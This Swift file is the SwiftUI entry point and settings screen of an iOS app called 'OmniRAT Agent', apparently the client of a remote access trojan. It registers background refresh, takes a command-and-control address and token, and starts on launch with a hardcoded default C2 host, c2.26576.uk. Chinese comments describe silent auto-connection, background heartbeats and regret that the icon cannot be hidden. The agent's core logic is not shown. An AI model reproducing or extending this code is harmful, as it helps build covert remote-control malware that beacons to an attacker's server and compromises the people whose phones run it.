import SwiftUI

@main
struct OmniRATAgentApp: App {
    init() {
        // BGTaskScheduler 必须在应用启动完成前注册
        Agent.registerBackgroundTask()
    }

    var body: some Scene {
        WindowGroup {
            AgentContentView()
        }
    }
}

@MainActor
struct AgentContentView: View {
    @StateObject private var agent = Agent.shared

    var body: some View {
        NavigationStack {
            Form {
                Section("C2") {
                    TextField("C2 地址", text: $agent.c2)
                        .keyboardType(.URL)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    TextField("令牌", text: $agent.token)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    Button(agent.running ? "停止 Agent" : "启动 Agent") {
                        agent.toggle()
                    }
                    .foregroundColor(agent.running ? .red : .blue)
                }
                Section("状态") {
                    Text(agent.status).font(.callout)
                    Text("阶段: " + agent.phase).font(.caption).foregroundColor(.secondary)
                    if !agent.lastResult.isEmpty {
                        Text(agent.lastResult).font(.caption).foregroundColor(.secondary)
                    }
                }
                Section("说明") {
                    Text("打开即自动上线（默认 C2: https://c2.26576.uk，无需填写）；前台时长轮询，退到后台后由系统 BGAppRefreshTask 定期唤醒做一次心跳。iOS 应用图标无法隐藏，属系统限制。")
                        .font(.caption)
                        .foregroundColor(.secondary)
                }
            }
            .navigationTitle("OmniRAT Agent")
            .onAppear { agent.autoStart() }
        }
    }
}
